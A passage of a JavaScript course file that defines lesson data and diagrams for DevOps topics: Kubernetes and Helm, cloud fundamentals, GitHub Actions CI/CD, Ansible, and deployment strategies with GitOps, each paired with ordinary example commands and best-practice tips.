"cols": ["Means", "Example", "Why it matters"], "rows": [["Liveness probe", "Restart the container if it fails.", "livenessProbe: httpGet: path: /healthz", "Recovers from deadlocks."], ["Readiness probe", "Send traffic only when ready.", "readinessProbe: httpGet: path: /ready", "Prevents errors during start-up and updates."], ["Requests and limits", "Reserve and cap resources.", "requests: cpu 250m memory 256Mi   limits: memory 512Mi", "Memory over the limit means OOMKilled."], ["Horizontal Pod Autoscaler", "Adds or removes pods by load.", "kubectl autoscale deployment web --cpu-percent=70 --min=2 --max=10", "Handles spikes cheaply."], ["Rolling update", "Replace pods gradually.", "maxSurge 1, maxUnavailable 0 (the default is 25% for both)", "Zero downtime deploys."], ["Rollback", "Return to the previous version.", "kubectl rollout undo deployment/web", "Fast recovery."], ["PodDisruptionBudget", "Keep a minimum available during maintenance.", "minAvailable: 2", "Safe node upgrades."]]}, {"label": "Helm and tools", "tag": "PACKAGING", "title": "Helm, kubectl power moves and debugging", "text": "Helm packages Kubernetes manifests as charts with values you can override per environment. For debugging, follow a fixed order: describe the object, read its events, check the logs, then exec in. Most failures are image pull errors, crash loops, pending pods or bad probes.", "idea": "kubectl describe and logs solve most problems. Learn the common error names.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Helm install", "Deploy a chart as a release.", "helm repo add jetstack https://charts.jetstack.io   helm install cert-manager jetstack/cert-manager -n cert-manager --create-namespace --set crds.enabled=true", "Reuse tested packages."], ["Helm upgrade and rollback", "Change or revert a release.", "helm upgrade cert-manager jetstack/cert-manager -n cert-manager   helm rollback cert-manager 1 -n cert-manager   helm list -A", "Versioned deployments."], ["Describe", "Show details and events.", "kubectl describe pod web-7d9f", "Events explain most failures."], ["Logs", "Container output.", "kubectl logs web-7d9f --previous   kubectl logs -f deploy/web", "--previous shows the crashed container."], ["Exec and port-forward", "Get inside or reach a pod.", "kubectl exec -it web-7d9f -- sh   kubectl port-forward svc/web 8080:80", "Test without exposing publicly."], ["ImagePullBackOff", "Cannot pull the image.", "Wrong name or tag, missing registry secret", "Check spelling and credentials."], ["CrashLoopBackOff", "Container keeps crashing.", "Bad config, missing secret, failing probe", "Read logs --previous."], ["Pending", "No node can run it.", "Not enough CPU or memory, no matching node", "describe shows the reason."]]}]
});

/* ---------- Cloud fundamentals lesson ---------- */
var CLOM=[[["Level", "Beginner"], ["Models", "IaaS PaaS SaaS"], ["Pay", "per use"], ["Security", "shared"]], [["Level", "Beginner"], ["Region", "e.g. ap-south-1 Mumbai"], ["HA", "2+ AZs"], ["DR", "2 regions"]], [["Level", "Intermediate"], ["CIDR", "10.0.0.0/16"], ["Public", "route to IGW"], ["Private", "via NAT"]], [["Level", "Intermediate"], ["AWS", "EC2 S3 RDS SQS"], ["Azure", "VM Blob SQL"], ["GCP", "GCE GCS Cloud SQL"]], [["Level", "Intermediate"], ["Tool", "Cost Explorer"], ["Alert", "budget 80 percent"], ["Habit", "delete idle"]]];
var CLON=[[["IaaS", "virtual servers", "server", "run"], ["PaaS", "run your code", "gear", "ok"], ["FaaS", "functions", "clock", "ok"], ["SaaS", "finished app", "cloud", "ok"], ["Region", "location", "disk", "ok"], ["Shared duty", "who secures what", "shield", "ok"]], [["Region", "ap-south-1", "cloud", "run"], ["AZ a", "data centre", "server", "ok"], ["AZ b", "data centre", "server", "ok"], ["Edge", "CDN cache", "gear", "ok"], ["Latency", "distance", "clock", "ok"], ["DR region", "backup site", "disk", "ok"]], [["VPC", "10.0.0.0/16", "cloud", "run"], ["Public subnet", "10.0.1.0/24", "server", "ok"], ["Private subnet", "10.0.2.0/24", "lock", "ok"], ["Internet GW", "door out", "gear", "ok"], ["NAT GW", "private outbound", "gear", "ok"], ["Security group", "instance firewall", "shield", "ok"]], [["Compute", "VMs, containers, functions", "server", "run"], ["Object storage", "S3", "disk", "ok"], ["Block storage", "EBS volumes", "disk", "ok"], ["Database", "RDS, DynamoDB", "file", "ok"], ["Queue", "SQS, Pub/Sub", "gear", "ok"], ["Load balancer", "ALB", "cloud", "ok"]], [["Tags", "owner, project", "file", "run"], ["Budgets", "alerts", "clock", "ok"], ["Right-size", "smaller VM", "gear", "ok"], ["Reserved / spot", "discounts", "cloud", "ok"], ["Cleanup", "remove idle", "disk", "ok"], ["IaC", "repeatable", "server", "ok"]]];
var CLOC=["More managed means less control", "Spread across zones for availability", "Public edge, private core", "Same blocks, different names", "Tag, budget, right-size"];
function CLOMetrics(s){return CLOM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawCLO(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=CLON[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,CLOC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'cloud',icon:'cloud',parts:[["server", {}, "Region", "A geographic area with several zones."], ["cloud", {}, "VPC", "Your private network in the cloud."], ["file", {"t": "doc"}, "Managed service", "Provider runs, patches and backs it up."], ["shield", {}, "Tag", "A label used for cost and ownership."]],name:'Cloud fundamentals',
  blurb:"Cloud models, regions and zones, VPC networking, core services and cost control, explained in a provider-neutral way with AWS examples.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawCLO,metrics:CLOMetrics,
  steps:[{"label": "Cloud basics", "tag": "MODEL", "title": "What the cloud is and the three service models", "text": "Cloud means renting computing from a provider instead of owning hardware. You pay for what you use and can add or remove capacity in minutes. The service model tells you how much the provider manages: infrastructure (IaaS), a platform (PaaS) or the whole application (SaaS). The shared responsibility model says the provider secures the cloud, you secure what you put in it.", "idea": "The more the provider manages, the less you control and the less you operate.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["IaaS", "You get virtual machines, disks and networks.", "AWS EC2, Azure VM, Google Compute Engine", "You manage OS, patches and apps."], ["PaaS", "You deploy code, the platform runs it.", "Elastic Beanstalk, App Service, Cloud Run", "Less to operate, less flexibility."], ["FaaS / serverless", "Run a function on demand.", "AWS Lambda, Azure Functions", "Pay per call, scales to zero."], ["SaaS", "Use a finished application.", "Gmail, Slack, GitHub", "Provider runs everything."], ["Public, private, hybrid", "Where it runs.", "Public cloud, own data centre, a mix", "Compliance and cost decide."], ["Shared responsibility", "Provider secures hardware and the service, you secure data, access and configuration.", "Open S3 bucket is your mistake", "Most cloud breaches are misconfiguration."], ["Pricing", "On-demand, reserved or spot.", "Spot can be up to 90 percent cheaper but may be reclaimed with 2 minutes notice", "Match pricing to the workload."]]}, {"label": "Regions and zones", "tag": "GEOGRAPHY", "title": "Regions, availability zones and edge", "text": "A region is a geographic area with several availability zones (AZs), which are separate data centres a few kilometres apart. Spreading across AZs survives a data centre failure. Spreading across regions survives a regional outage and puts data closer to users. A CDN caches content at edge locations worldwide.", "idea": "Two AZs for high availability, two regions for disaster recovery.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Region", "An independent geographic area.", "us-east-1, eu-west-1, ap-south-1", "Choose near users and by data rules."], ["Availability zone", "One or more isolated data centres in a region.", "ap-south-1a, ap-south-1b", "Run at least two for high availability."], ["Edge location", "Cache points close to users.", "CloudFront, Cloudflare", "Faster pages and less load on the origin."], ["Latency and data residency", "Distance adds delay and laws limit where data can live.", "Indian data in India", "Plan region choice early."], ["High availability", "Survive a zone failure.", "Servers in two AZs behind a load balancer", "Removes single points of failure."], ["Disaster recovery", "Survive a region failure.", "Backups and a standby in another region", "Defined by RTO and RPO."], ["RTO and RPO", "How long to recover, how much data you can lose.", "RTO 1 hour, RPO 5 minutes", "Drives cost and design."]]}, {"label": "VPC", "tag": "NETWORK", "title": "Virtual private cloud: subnets, routes and gateways", "text": "A VPC is your private network in the cloud. You divide it into subnets. Public subnets have a route to an internet gateway. Private subnets reach the internet only through a NAT gateway and cannot be reached from outside. Security groups act as firewalls on each instance. Put web servers in public or behind a load balancer, databases in private.", "idea": "Public for load balancers, private for apps and databases.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["VPC and CIDR", "The network and its address range.", "10.0.0.0/16", "Plan ranges so networks never overlap."], ["Subnets", "Slices of the VPC, each in one AZ.", "10.0.1.0/24 public, 10.0.2.0/24 private", "One public and one private per AZ."], ["Route table", "Rules for where traffic goes.", "0.0.0.0/0 to igw-123", "Public means a route to the internet gateway."], ["Internet and NAT gateways", "Door in and out.", "IGW for public, NAT for private outbound", "Private servers can update but not be reached."], ["Security group", "Stateful allow rules on an instance.", "Allow 443 from anywhere, 5432 from the app group", "Reference groups, not IPs."], ["Network ACL", "Stateless rules on a subnet.", "Deny a bad range", "A second layer."], ["Peering and VPN", "Connect networks.", "VPC peering, site-to-site VPN, Transit Gateway", "Connect VPCs and offices."]]}, {"label": "Core services", "tag": "BUILDING BLOCKS", "title": "Compute, storage, database and messaging", "text": "Every cloud offers the same building blocks under different names. Know the category first, then the provider name. Use managed services (databases, queues) when you can: the provider handles patching, backups and failover.", "idea": "Choose managed services unless you have a reason to run it yourself.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Compute", "Run code.", "EC2 virtual servers, ECS/EKS containers, Lambda functions", "Pick by control versus effort."], ["Object storage", "Files by key, huge scale.", "S3, Azure Blob, Google Cloud Storage", "Backups, logs, static sites."], ["Block storage", "Disks attached to a server.", "EBS", "Boot volumes and databases on VMs."], ["Managed databases", "Relational or NoSQL run by the provider.", "RDS, Aurora, DynamoDB", "Automated backups and failover."], ["Messaging", "Decouple parts of a system.", "SQS, SNS, Kafka (MSK), Pub/Sub", "Absorb spikes and retry failures."], ["Load balancer and DNS", "Spread traffic and name things.", "Application Load Balancer, Route 53", "Entry point to your service."], ["IAM", "Identity and permissions.", "Roles for services, least privilege", "Secures everything else."]]}, {"label": "Cost and operations", "tag": "FINOPS", "title": "Cost control and good cloud habits", "text": "The cloud makes it easy to spend money. Tag every resource, set budgets and alerts, delete what you do not use and right-size instances. Prefer roles over long-lived keys, enable MFA, turn on logging and keep everything in code so you can rebuild it.", "idea": "Tag, budget, alert, right-size, automate.", "scene": {"k": 4}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Tags", "Label resources with owner, project and environment.", "env=prod team=payments", "You cannot manage cost you cannot attribute."], ["Budgets and alerts", "Notify before the bill surprises you.", "Alert at 50, 80 and 100 percent", "Catches mistakes and attacks quickly."], ["Right-sizing", "Match instance size to real use.", "CPU always under 10 percent means go smaller", "Biggest saving for most teams."], ["Savings plans and spot", "Commit for discounts or use spare capacity.", "1-year plan, spot for batch jobs", "Spot suits fault-tolerant work."], ["Idle resources", "Unattached disks, old snapshots, forgotten test servers.", "Weekly cleanup", "Quiet source of waste."], ["Security basics", "Protect the account.", "MFA on root, no root keys, CloudTrail on, least privilege", "Account compromise is costly."], ["Everything as code", "Rebuild any environment.", "Terraform for network and servers", "Makes cleanup and recovery easy."]]}]
});

/* ---------- CI/CD with GitHub Actions lesson ---------- */
var ACTM=[[["Level", "Beginner"], ["CI", "merge often"], ["CD", "release ready"], ["Tools", "Actions, Jenkins, GitLab"]], [["Level", "Beginner"], ["File", ".github/workflows/*.yml"], ["Runner", "ubuntu-latest"], ["Trigger", "push, pull_request"]], [["Level", "Intermediate"], ["Use", "${{ secrets.NAME }}"], ["Cloud", "OIDC role"], ["Gate", "environment approval"]], [["Level", "Intermediate"], ["Target", "under 10 min"], ["Tag", "commit SHA"], ["Gate", "smoke tests"]]];
var ACTN=[[["Commit", "push code", "file", "run"], ["Build", "compile, package", "gear", "ok"], ["Test", "unit, lint", "shield", "ok"], ["Artifact", "image, zip", "disk", "ok"], ["Deploy", "to staging", "cloud", "ok"], ["Approve", "prod gate", "key", "ok"]], [["on", "trigger", "clock", "run"], ["jobs", "units of work", "gear", "ok"], ["runs-on", "runner", "server", "ok"], ["steps", "commands", "file", "ok"], ["uses", "reusable action", "cloud", "ok"], ["needs", "job order", "key", "ok"]], [["secrets", "encrypted values", "lock", "run"], ["OIDC", "short-lived creds", "key", "ok"], ["environment", "staging, prod", "cloud", "ok"], ["approval", "manual gate", "shield", "ok"], ["concurrency", "one deploy at a time", "clock", "ok"], ["permissions", "least privilege", "gear", "ok"]], [["lint, test", "fast checks", "shield", "run"], ["build image", "once", "server", "ok"], ["scan", "trivy, SAST", "lock", "ok"], ["push", "registry", "cloud", "ok"], ["deploy staging", "auto", "gear", "ok"], ["promote prod", "approved", "key", "ok"]]];
var ACTC=["Commit, build, test, deploy", ".github/workflows/ci.yml", "OIDC beats stored keys", "Fail fast, promote the same image"];
function ACTMetrics(s){return ACTM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawACT(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=ACTN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,ACTC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'actions',icon:'gear',parts:[["server", {}, "Runner", "The machine that runs a job."], ["cloud", {}, "Workflow", "YAML that defines the pipeline."], ["file", {"t": "doc"}, "Artifact", "The built output to promote."], ["shield", {}, "Secret", "Encrypted credential available to jobs."]],name:'CI/CD with GitHub Actions',
  blurb:"Continuous integration and delivery, workflow YAML, secrets and OIDC, environments and a complete pipeline from commit to production.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawACT,metrics:ACTMetrics,
  steps:[{"label": "Concepts", "tag": "CI", "title": "Continuous integration and delivery explained", "text": "Continuous integration means every change is merged often and automatically built and tested. Continuous delivery means every passing change is ready to release. Continuous deployment goes one step further and releases it automatically. The pipeline is the automated path from commit to production.", "idea": "CI gives fast feedback. CD makes releases boring.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Continuous integration", "Merge to main often, build and test automatically.", "Every pull request runs tests", "Finds breakage in minutes."], ["Continuous delivery", "Every green build can be released.", "Manual approval before production", "Release is a decision, not a project."], ["Continuous deployment", "Green builds go to production automatically.", "Needs strong tests and monitoring", "Fastest feedback, highest discipline."], ["Pipeline stages", "Ordered steps with gates.", "lint, test, build, scan, deploy", "Fail early and cheaply."], ["Artifacts", "The output you promote.", "Docker image tagged by commit", "Never rebuild for production."], ["Trunk-based development", "Short-lived branches, merge daily.", "Feature flags hide unfinished work", "Avoids painful merges."]]}, {"label": "Workflow file", "tag": "ACTIONS", "title": "Your first GitHub Actions workflow", "text": "A workflow is a YAML file in .github/workflows. It has triggers (on), jobs, and steps. Each job runs on a fresh runner. Steps either run shell commands or use reusable actions. Pin actions to a version or commit hash.", "idea": "on: when. jobs: what. steps: how.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Triggers", "Events that start it.", "on: push: branches: [main]  pull_request:  workflow_dispatch:  schedule: - cron: \"0 3 * * *\"", "Run tests on every pull request."], ["Jobs and runners", "Each job runs on its own machine.", "jobs: test: runs-on: ubuntu-latest", "Jobs run in parallel unless you use needs."], ["Steps", "Ordered actions inside a job.", "- uses: actions/checkout@v6   - run: npm ci   - run: npm test", "Checkout first, or there is no code."], ["needs", "Run jobs in order.", "deploy: needs: [test, build]", "Deploy only after tests pass."], ["Matrix", "Same job across versions.", "strategy: matrix: node: [22, 24]", "Test on several versions at once."], ["Caching", "Reuse dependencies.", "uses: actions/setup-node@v6 with: cache: npm", "Faster pipelines."], ["Artifacts", "Share files between jobs.", "uses: actions/upload-artifact@v6", "Pass build output to deploy."]]}, {"label": "Secrets and deploy", "tag": "RELEASE", "title": "Secrets, environments and deploying safely", "text": "Store credentials in repository or environment secrets, never in the file. Better still, use OpenID Connect so the workflow gets short-lived cloud credentials without stored keys. Environments add approvals and protection rules for production, and give each stage its own secrets.", "idea": "No long-lived keys in CI. Use OIDC and least-privilege roles.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Secrets", "Encrypted values available to workflows.", "env: TOKEN: ${{ secrets.DEPLOY_TOKEN }}", "Never print them. Logs mask them, but do not rely on that."], ["OIDC to the cloud", "Exchange a signed token for temporary credentials.", "permissions: id-token: write   aws-actions/configure-aws-credentials with role-to-assume", "No access keys stored in GitHub."], ["Environments", "Named targets with rules.", "environment: production (required reviewers)", "Approvals and separate secrets."], ["GITHUB_TOKEN permissions", "Limit what the default token can do.", "permissions: contents: read", "Least privilege for every workflow."], ["Third-party actions", "Code you run with your secrets.", "Pin to a commit SHA, review sources", "Supply-chain risk."], ["Pull requests from forks", "Secrets are not exposed to forks by default.", "Avoid pull_request_target unless you understand it", "Common attack path."], ["Concurrency", "Avoid overlapping deploys.", "concurrency: group: deploy-prod", "Prevents races."]]}, {"label": "Pipeline design", "tag": "QUALITY", "title": "A complete pipeline: test, build, scan, deploy", "text": "A good pipeline fails fast: lint and unit tests first, then build the image once, scan it, push it with the commit hash as the tag, deploy to staging, run smoke tests, then promote to production. Keep it under ten minutes and make failures easy to read.", "idea": "Build once, scan, tag by commit, promote the same image.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Fail fast", "Cheap checks first.", "Lint and unit tests before building images", "Saves minutes and money."], ["Build once", "One artifact for all environments.", "ghcr.io/me/app:${{ github.sha }}", "Staging and production run the same bytes."], ["Scan", "Security checks in the pipeline.", "trivy image, dependency audit, secret scanning", "Block high severity findings."], ["Deploy and verify", "Release then check.", "kubectl set image ... && curl /healthz", "Roll back automatically if checks fail."], ["Flaky tests", "Tests that sometimes fail.", "Quarantine and fix, never ignore", "Flaky tests destroy trust in CI."], ["Other tools", "Same ideas, different syntax.", "Jenkins (Jenkinsfile), GitLab CI (.gitlab-ci.yml), CircleCI", "Learn the concepts once."], ["Branch protection", "Require checks before merge.", "Require status checks and one review", "Keeps main always releasable."]]}]
});

/* ---------- Ansible and configuration management lesson ---------- */
var ANSM=[[["Level", "Beginner"], ["Language", "YAML"], ["Transport", "SSH"], ["Property", "idempotent"]], [["Level", "Beginner"], ["File", "inventory.ini"], ["Test", "-m ping"], ["Vars", "group_vars/"]], [["Level", "Intermediate"], ["Run", "ansible-playbook site.yml"], ["Dry run", "--check --diff"], ["Limit", "--limit web1"]], [["Level", "Advanced"], ["Layout", "roles/name/tasks"], ["Lint", "ansible-lint"], ["Share", "Galaxy"]]];
var ANSN=[[["Control node", "you run it", "server", "run"], ["Inventory", "list of hosts", "file", "ok"], ["Playbook", "YAML plan", "gear", "ok"], ["Module", "apt, copy, service", "key", "ok"], ["SSH", "agentless", "lock", "ok"], ["Managed nodes", "your servers", "cloud", "ok"]], [["hosts.ini", "static list", "file", "run"], ["groups", "web, db", "server", "ok"], ["group_vars", "shared settings", "gear", "ok"], ["host_vars", "per host", "gear", "ok"], ["SSH key", "login", "key", "ok"], ["ping", "test", "clock", "ok"]], [["hosts", "target group", "server", "run"], ["tasks", "ordered", "gear", "ok"], ["template", "config from vars", "file", "ok"], ["notify", "on change", "clock", "ok"], ["handler", "restart service", "key", "ok"], ["--check", "dry run", "shield", "ok"]], [["role", "reusable unit", "file", "run"], ["defaults", "overridable vars", "gear", "ok"], ["Galaxy", "shared roles", "cloud", "ok"], ["ansible-lint", "style and bugs", "shield", "ok"], ["Molecule", "test roles", "server", "ok"], ["CI", "run on change", "clock", "ok"]]];
var ANSC=["Agentless, SSH, idempotent", "ansible all -m ping", "Change file, notify, restart once", "Roles in Git, linted, tested"];
function ANSMetrics(s){return ANSM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawANS(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=ANSN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,ANSC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'ansible',icon:'gear',parts:[["server", {}, "Control node", "The machine where you run Ansible."], ["cloud", {}, "Inventory", "Hosts and groups to manage."], ["file", {"t": "doc"}, "Playbook", "YAML that describes the desired state."], ["shield", {}, "Vault", "Encrypted secrets in Git."]],name:'Ansible and configuration management',
  blurb:"Agentless configuration management: inventory, playbooks, handlers, templates, roles and how it fits with Terraform.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawANS,metrics:ANSMetrics,
  steps:[{"label": "Why Ansible", "tag": "CONFIG", "title": "Configuration management and idempotency", "text": "Configuration management keeps many servers in the same known state. Ansible connects over SSH, needs no agent on the servers and describes the desired state in YAML. Its modules are idempotent: running a playbook twice changes nothing the second time.", "idea": "Describe the end state, not the steps. Run it as often as you like.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Agentless", "Nothing to install on servers.", "SSH and Python are enough", "Easy to start."], ["Idempotent", "Same result however often you run it.", "state: present, state: started", "Safe repeated runs and drift correction."], ["Inventory", "Which hosts exist and how they group.", "[web] web1 web2   [db] db1", "Groups let one play target many hosts."], ["Playbook", "Ordered plays with tasks.", "- hosts: web  tasks: - name: install nginx ...", "The unit of automation."], ["Modules", "Small tools for one job.", "apt, dnf, copy, template, service, user, file", "Prefer modules over shell commands."], ["Versus Terraform", "Terraform creates infrastructure, Ansible configures it.", "Terraform builds the VM, Ansible installs nginx", "Use both together."]]}, {"label": "Inventory", "tag": "HOSTS", "title": "Inventory, variables and connecting", "text": "The inventory lists hosts and groups. Variables can be set per host, per group or for all. Connect with SSH keys, never passwords in files. Test connectivity with the ping module before running anything big.", "idea": "ansible all -m ping proves SSH, Python and sudo work.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["INI inventory", "Simple host list.", "[web]\\nweb1 ansible_host=10.0.1.10 ansible_user=ubuntu", "Start here."], ["YAML inventory", "Same data in YAML.", "all: children: web: hosts: web1:", "Better for nested groups."], ["Variables", "Values used in tasks and templates.", "group_vars/web.yml: http_port: 80", "Keep differences out of the tasks."], ["Connection", "SSH keys and sudo.", "ansible_user=ubuntu ansible_become=true", "Never store passwords in plain text."], ["Ad hoc commands", "One-off tasks without a playbook.", "ansible web -m apt -a \"name=nginx state=present\" -b", "Quick fixes and checks."], ["Dynamic inventory", "Hosts come from the cloud API.", "aws_ec2 plugin", "Servers change, so the list should too."], ["Vault", "Encrypt secret variables.", "ansible-vault encrypt group_vars/all/secret.yml", "Safe to store in Git."]]}, {"label": "Playbooks", "tag": "TASKS", "title": "Writing playbooks: tasks, handlers and templates", "text": "A play targets a group of hosts and runs tasks in order. Handlers run only when notified by a change, such as restarting a service after its config file changed. Templates (Jinja2) generate config files from variables. Run with --check first to see what would change.", "idea": "Task changes the file, handler restarts the service, once.", "scene": {"k": 2}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Play structure", "Hosts, become, tasks.", "- hosts: web\\n  become: true\\n  tasks: ...", "Readable top to bottom."], ["Package and service", "Install and start.", "- apt: name=nginx state=present   - service: name=nginx state=started enabled=true", "Idempotent state, not commands."], ["Template", "Render a config with variables.", "- template: src=nginx.conf.j2 dest=/etc/nginx/nginx.conf notify: restart nginx", "Different values per environment."], ["Handlers", "Run once at the end if notified.", "handlers: - name: restart nginx service: name=nginx state=restarted", "Avoids needless restarts."], ["Conditionals and loops", "Run only when needed, repeat for a list.", "when: ansible_os_family == \"Debian\"   loop: [git, curl]", "One playbook, many systems."], ["Dry run", "See changes without making them.", "ansible-playbook site.yml --check --diff", "Always before production."], ["Debug", "Print and register values.", "- debug: var=result", "Find out why a task did something."]]}, {"label": "Roles", "tag": "REUSE", "title": "Roles, collections and good practice", "text": "A role packages tasks, handlers, templates and defaults in a standard folder layout so you can reuse it. Collections bundle roles and modules. Keep playbooks small, store them in Git, test with ansible-lint and Molecule, and run them from CI.", "idea": "One role per job: nginx, postgres, hardening. Compose them in site.yml.", "scene": {"k": 3}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Role layout", "Standard folders.", "roles/nginx/tasks/main.yml, handlers, templates, defaults", "Everyone knows where things are."], ["Using roles", "Call from a playbook.", "- hosts: web roles: [common, nginx]", "Compose servers from roles."], ["Galaxy and collections", "Download community content.", "ansible-galaxy collection install community.general", "Review code before use."], ["Lint and test", "Catch problems early.", "ansible-lint site.yml   molecule test", "Add to the pipeline."], ["Hardening role", "Apply security baselines.", "SSH config, firewall, auditd, users", "Ties to the Linux hardening lesson."], ["Pull versus push", "Push from a control node, or run ansible-pull on a schedule.", "ansible-pull -U repo.git site.yml", "Pull helps with servers behind firewalls."], ["With Terraform", "Terraform provisions, Ansible configures.", "Terraform output feeds the inventory", "A common pairing."]]}]
});

/* ---------- Deployments and GitOps lesson ---------- */
var DEPM=[[["Level", "Intermediate"], ["Safest", "canary"], ["Fastest back", "blue-green"], ["Cheapest", "rolling"]], [["Level", "Intermediate"], ["Trigger", "error rate up"], ["Action", "rollback"], ["Time", "minutes"]], [["Level", "Advanced"], ["Tools", "Argo CD, Flux"], ["Model", "pull"], ["Rollback", "git revert"]], [["Level", "Advanced"], ["Semver", "MAJOR.MINOR.PATCH"], ["Notes", "conventional commits"], ["Tool", "Argo Rollouts"]]];
var DEPN=[[["Recreate", "stop, start", "server", "bad"], ["Rolling", "one by one", "gear", "ok"], ["Blue-green", "switch all", "cloud", "ok"], ["Canary", "5 percent first", "shield", "ok"], ["Feature flag", "toggle", "key", "ok"], ["Rollback", "go back", "clock", "ok"]], [["smoke test", "is it up", "shield", "run"], ["SLO check", "errors, latency", "clock", "ok"], ["auto rollback", "on breach", "gear", "ok"], ["previous image", "kept", "disk", "ok"], ["approval", "manual gate", "key", "ok"], ["freeze", "change window", "lock", "ok"]], [["Git repo", "desired state", "file", "run"], ["Pull request", "review", "key", "ok"], ["Argo CD / Flux", "controller", "gear", "ok"], ["Cluster", "actual state", "server", "ok"], ["Drift", "detected", "shield", "bad"], ["Sync", "fix", "clock", "ok"]], [["Argo Rollouts", "canary steps", "gear", "run"], ["analysis", "metrics query", "clock", "ok"], ["semver", "1.4.2", "key", "ok"], ["changelog", "what changed", "file", "ok"], ["tags", "git tag v1.4.2", "file", "ok"], ["A/B", "compare versions", "cloud", "ok"]]];
var DEPC=["Limit the blast radius", "Gate, watch, roll back", "Git is the truth, the cluster follows", "Metrics decide the rollout"];
function DEPMetrics(s){return DEPM[s.k].map(function(r){return [r[0],r[1],'ok']})}
function drawDEP(s){
  IOY=70;var o='',q=Qnew(),k=s.k,N=DEPN[k],xs=[0.4,4.9,9.4],n=N.length,ys=n<=3?[2.6]:[0.2,5.2];
  N.forEach(function(d,i){var r=n<=3?0:(i<3?0:1),c=i%3;o+=fnode(q,n<=3?xs[i]:xs[c],ys[r],d[0],d[3],d[2],d[1])});
  o+=chip(330,30,DEPC[k],null);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'deploy',icon:'cloud',parts:[["server", {}, "Release", "A new version reaching users."], ["cloud", {}, "Canary", "Small share of traffic on the new version."], ["file", {"t": "doc"}, "Manifest repo", "Git repo holding desired state."], ["shield", {}, "Controller", "Keeps the cluster equal to Git."]],name:'Deployments and GitOps',
  blurb:"Release strategies (rolling, blue-green, canary), rollback and release gates, GitOps with Argo CD and progressive delivery.",
  legend:[["c-req", "current topic"], ["c-res", "related"], ["c-bad", "risk"]],
  draw:drawDEP,metrics:DEPMetrics,
  steps:[{"label": "Strategies", "tag": "RELEASE", "title": "Rolling, blue-green and canary releases", "text": "How you release matters as much as what you release. A rolling update replaces instances gradually. Blue-green runs two full environments and switches traffic at once. A canary sends a small share of users to the new version first and watches the metrics. Each trades speed, cost and risk differently.", "idea": "Smaller blast radius and a fast way back beat a perfect release.", "scene": {"k": 0}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Recreate", "Stop the old, start the new.", "Short downtime accepted", "Simple, but users see an outage."], ["Rolling update", "Replace instances in small batches.", "Kubernetes default: maxSurge 25%, maxUnavailable 25%", "No downtime and low extra cost, rollback is another rollout."], ["Blue-green", "Two environments, switch the router.", "Blue is live, deploy to green, test, flip the load balancer", "Instant rollback, double the capacity during release."], ["Canary", "Send a small share of traffic to the new version.", "5 percent, then 25, 50, 100 if errors stay flat", "Real traffic finds problems early."], ["Feature flags", "Ship code turned off, enable later.", "if flag(\"new-checkout\") ...", "Separates deploy from release."], ["Database changes", "Schemas must work with old and new code.", "Expand, migrate, contract", "Breaking migrations make rollback impossible."]]}, {"label": "Rollback and checks", "tag": "SAFETY", "title": "Health checks, automatic rollback and release gates", "text": "A release is safe only if something checks it. After deploying, run smoke tests and watch error rate and latency against a baseline. If they cross a threshold, roll back automatically. Keep the previous version available and make rollback a one-command, rehearsed action.", "idea": "Decide the rollback trigger before you deploy, not during the outage.", "scene": {"k": 1}, "cols": ["Means", "Example", "Why it matters"], "rows": [["Smoke tests", "A few quick checks after deploy.", "curl -f https://app/healthz", "Catches a totally broken release."], ["Metrics gate", "Compare to the baseline.", "Error rate under 1 percent, p95 under 500 ms", "Catches subtle regressions."], ["Automatic rollback", "Revert when a gate fails.", "kubectl rollout undo deployment/web", "Restores service before humans wake."], ["Keep old versions", "Tags and images stay available.", "myapp:1.4.1 remains in the registry", "Rollback needs something to roll back to."], ["Approvals and windows", "Humans in the loop for risky changes.", "Production environment needs a reviewer", "Balance safety and speed."], ["Post-deploy review", "Record what changed and what happened.", "Release notes, change log", "Helps debugging later."]]}, {"label": "GitOps", "tag": "GITOPS", "title": "GitOps: Git as the source of 